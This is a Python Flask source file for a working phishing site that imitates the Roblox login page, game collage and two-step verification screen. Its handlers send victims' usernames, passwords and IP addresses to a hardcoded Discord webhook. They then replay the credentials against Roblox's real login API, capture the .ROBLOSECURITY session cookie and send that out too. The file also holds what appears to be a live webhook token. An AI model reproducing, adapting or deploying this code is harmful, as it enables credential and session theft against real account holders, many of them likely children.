from flask import Flask, request, render_template_string
import requests, os, datetime

app = Flask(__name__)

WEBHOOK = "https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X"
PROXY = None

LOGO = """<svg width="92" height="26" viewBox="0 0 92 26" xmlns="http://www.w3.org/2000/svg"><g transform="rotate(-13 11 13)"><rect x="1" y="3" width="20" height="20" rx="2" fill="#fff"/><rect x="6" y="8" width="10" height="10" rx="1" fill="#191b1d"/></g><text x="30" y="20" font-family="Builder Sans, Arial, sans-serif" font-weight="900" font-size="18" letter-spacing="1" fill="#fff">ROBLOX</text></svg>"""

GAME_CARDS = """
<div class="tile t1"><span>DOORS</span></div>
<div class="tile t2"><span>Blox Fruits</span></div>
<div class="tile t3"><span>PIGGY</span></div>
<div class="tile t4"><span>Adopt Me!</span></div>
<div class="tile t5"><span>DRIVING EMPIRE</span></div>
<div class="tile t6"><span>FIELD TRIP Z</span></div>
<div class="tile t7"><span>Dandy's World</span></div>
<div class="tile t8"><span>DUNGEON QUEST</span></div>
<div class="tile t9"><span>SHAWARMA ANOMALIES</span></div>
<div class="tile t10"><span>DUELING GROUNDS</span></div>
<div class="tile t11"><span>FISCH</span></div>
<div class="tile t12"><span>UNIVERSE FOOTBALL</span></div>
"""

PAGE = """<!doctype html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Roblox</title>
<link rel="icon" type="image/x-icon" href="https://www.roblox.com/favicon.ico">
<style>
*{box-sizing:border-box;margin:0;padding:0}
html,body{min-height:100%;background:#000;color:#fff;font-family:"Builder Sans","Helvetica Neue",Segoe UI,Arial,sans-serif;overflow-x:hidden}
.nav{position:fixed;top:0;left:0;right:0;height:52px;background:#191b1d;border-bottom:1px solid #2a2d30;display:flex;align-items:center;padding:0 22px;z-index:20;gap:26px}
.nav .links{display:flex;gap:22px;font-size:14px;font-weight:700;color:#fff}
.nav .links span{opacity:.95}
.nav .search{margin-left:auto;background:#232527;border:1px solid #393b3d;border-radius:8px;padding:8px 14px;color:#8c9196;font-size:13px;width:300px}
.nav .signup{background:#335fff;color:#fff;padding:8px 14px;border-radius:8px;font-size:13px;font-weight:700}
.stage{position:fixed;inset:52px 0 0 0;overflow:hidden;background:#050506}
.collage{position:absolute;inset:-12%;display:grid;grid-template-columns:repeat(5,1fr);grid-auto-rows:190px;gap:18px;transform:rotate(-10deg) scale(1.15);opacity:.9;filter:saturate(.95) brightness(.82)}
.tile{border-radius:10px;position:relative;overflow:hidden;display:grid;place-items:center;box-shadow:0 12px 30px rgba(0,0,0,.55);border:1px solid rgba(255,255,255,.12)}
.tile span{position:absolute;bottom:12px;left:12px;font-weight:900;font-size:19px;letter-spacing:.5px;text-shadow:0 2px 10px #000}
.tile:before{content:"";position:absolute;inset:0;background:radial-gradient(circle at 35% 25%,rgba(255,255,255,.28),transparent 55%)}
.t1{background:linear-gradient(135deg,#2d1b4e,#d11b3a 60%,#1c0d14)}
.t2{background:linear-gradient(135deg,#0d3b66,#2ec4b6 55%,#ffbf69)}
.t3{background:linear-gradient(135deg,#ff5d8f,#ff8fab 50%,#7b2cbf)}
.t4{background:linear-gradient(135deg,#ffd166,#ef476f 60%,#118ab2)}
.t5{background:linear-gradient(135deg,#101820,#00d4ff 60%,#005f73)}
.t6{background:linear-gradient(135deg,#3a0ca3,#f72585 55%,#4cc9f0)}
.t7{background:linear-gradient(135deg,#52b788,#d8f3dc 40%,#f77f00)}
.t8{background:linear-gradient(135deg,#22223b,#9a8c98 55%,#c9ada7)}
.t9{background:linear-gradient(135deg,#7f1d1d,#f59e0b 60%,#111827)}
.t10{background:linear-gradient(135deg,#1e3a8a,#38bdf8 55%,#312e81)}
.t11{background:linear-gradient(135deg,#065f46,#34d399 55%,#0f172a)}
.t12{background:linear-gradient(135deg,#6b21a8,#f97316 60%,#1f2937)}
.vignette{position:absolute;inset:0;background:radial-gradient(circle at 50% 45%,rgba(0,0,0,.12),rgba(0,0,0,.78) 90%)}
.modal{position:relative;z-index:10;margin:7vh auto 0;width:410px;max-width:92vw;background:#191b1d;border:1px solid #2c2f33;border-radius:12px;padding:28px 26px;box-shadow:0 24px 80px rgba(0,0,0,.85)}
.modal h1{font-size:26px;font-weight:800;text-align:center;margin:0 0 20px;letter-spacing:.2px}
.field{margin-bottom:12px;position:relative}
.field input{width:100%;padding:13px 14px;background:#232527;border:1px solid #393b3d;border-radius:8px;color:#fff;font-size:15px;outline:none}
.field input::placeholder{color:#b8bcc0}
.field input:focus{border-color:#fff}
.btn{width:100%;padding:13px;border-radius:8px;font-size:15px;font-weight:700;cursor:pointer;border:1px solid #393b3d;background:#232527;color:#fff;margin-bottom:10px}
.btn.login{background:#191b1d;border:1px solid #6b6f73}
.btn:hover{background:#2b2f33}
.btn.primary{background:#00a2ff;border-color:#00a2ff;color:#fff}
.forgot{display:block;text-align:center;font-size:14px;font-weight:700;color:#fff;text-decoration:none;margin:14px 0 18px}
.divider{height:1px;background:#2a2d30;margin:0 0 16px}
.signup{text-align:center;font-size:14px;font-weight:700;color:#fff;margin-top:16px}
.signup a{color:#fff}
.terms{text-align:center;font-size:11px;color:#8c9196;margin-top:16px;line-height:1.45}
.twofa-box{display:none;margin-top:4px}
@media(max-width:600px){.nav .links,.nav .search{display:none}.modal{margin-top:5vh}.collage{grid-template-columns:repeat(3,1fr)}}
</style></head><body>
<div class="nav">
  <div class="logo">""" + LOGO + """</div>
  <div class="links"><span>Charts</span><span>Marketplace</span><span>Create</span><span>Robux</span></div>
  <div class="search">Search</div>
  <div class="signup">Sign Up</div>
</div>
<div class="stage">
  <div class="collage">""" + GAME_CARDS + """</div>
  <div class="vignette"></div>
  <div class="modal">
    <h1>Login to Roblox</h1>
    <form method="POST" action="/login" id="loginForm">
      <div class="field"><input name="username" placeholder="Username/Email/Phone" autocomplete="username" required autofocus></div>
      <div class="field"><input name="password" type="password" placeholder="Password" autocomplete="current-password" required></div>
      <button class="btn login" type="submit">Log In</button>
    </form>
    <a class="forgot" href="#">Forgot Password or Username?</a>
    <div class="divider"></div>
    <button class="btn" type="button">Email Me a One-Time Code</button>
    <button class="btn" type="button">Quick Sign-In</button>
    <button class="btn" type="button">Other sign-in options</button>
    <div class="signup">Don't have an account? <a href="https://www.roblox.com/">Sign Up</a></div>
    <div class="terms">By logging in, you agree to the Roblox Terms of Use and Privacy Policy.</div>
  </div>
</div>
</body></html>"""

TWOFA = """<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Roblox</title>
<link rel="icon" href="https://www.roblox.com/favicon.ico"><style>
*{box-sizing:border-box}body{margin:0;min-height:100vh;display:grid;place-items:center;background:#000;color:#fff;font-family:"Builder Sans",Segoe UI,Arial,sans-serif}
.card{width:410px;max-width:92vw;background:#191b1d;border:1px solid #2c2f33;border-radius:12px;padding:28px 26px;box-shadow:0 24px 80px #000c}
h2{text-align:center;font-size:24px;margin:0 0 10px}.sub{text-align:center;color:#b8bcc0;font-size:13px;margin-bottom:20px;line-height:1.5}
input{width:100%;padding:14px;font-size:22px;letter-spacing:8px;text-align:center;background:#232527;border:1px solid #393b3d;border-radius:8px;color:#fff;margin-bottom:14px}
button{width:100%;padding:13px;background:#00a2ff;color:#fff;border:0;border-radius:8px;font-size:15px;font-weight:700;cursor:pointer}
</style></head><body><div class="card"><h2>Two-Step Verification</h2>
<p class="sub">Enter the 6-digit code from your authenticator app to continue logging in.</p>
<form method="POST" action="/twofa?cid={{cid}}"><input name="code" maxlength="6" placeholder="••••••" autofocus required><button>Verify</button></form></div></body></html>"""

def send(title, fields):
    try:
        requests.post(WEBHOOK, json={
            "username": "Roblox Security",
            "avatar_url": "https://www.roblox.com/favicon.ico",
            "embeds": [{"title": title, "color": 0x00FF88, "fields": fields,
                        "timestamp": datetime.datetime.utcnow().isoformat() + "Z"}]
        }, timeout=6)
    except Exception:
        pass

def auth(u, p):
    s = requests.Session()
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Origin": "https://www.roblox.com",
        "Referer": "https://www.roblox.com/",
        "Accept": "application/json, text/plain, */*",
    })
    if PROXY:
        s.proxies = {"http": PROXY, "https": PROXY}
    try:
        r = s.post("https://auth.roblox.com/v1/login", timeout=12)
    except Exception:
        return None, None, "csrf_err"
    t = r.headers.get("x-csrf-token")
    if not t:
        return None, None, "no_csrf"
    s.headers["x-csrf-token"] = t
    try:
        r = s.post("https://auth.roblox.com/v1/login", json={
            "ctype": "Email" if "@" in u else "Username",
            "cvalue": u, "password": p
        }, timeout=12)
    except Exception:
        return None, None, "login_err"
    body = ""
    b = {}
    try:
        body = r.text[:400]
        b = r.json() if r.text else {}
    except Exception:
        pass
    send("DBG", [{"name": "st", "value": str(r.status_code), "inline": True},
                 {"name": "body", "value": body or "-", "inline": False}])
    if b.get("twoStepVerificationData"):
        return None, b["twoStepVerificationData"][0]["challengeId"], "2fa"
    ck = next((c.value for c in s.cookies if c.name == ".ROBLOSECURITY" and c.value), None)
    return ck, None, "ok"

@app.route("/")
def index():
    return PAGE

@app.route("/login", methods=["POST"])
def login():
    u = request.form.get("username", "")
    p = request.form.get("password", "")
    send("Creds", [
        {"name": "User", "value": u or "?", "inline": True},
        {"name": "Pass", "value": p or "?", "inline": True},
        {"name": "IP", "value": request.headers.get("X-Forwarded-For", request.remote_addr) or "?", "inline": False}
    ])
    ck, cid, state = auth(u, p)
    if ck:
        send("COOKIE", [{"name": ".ROBLOSECURITY", "value": f"```{ck[:1900]}```"}])
    if cid:
        return TWOFA.replace("{{cid}}", str(cid))
    return "ok"

@app.route("/twofa", methods=["POST"])
def twofa():
    return "ok"

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
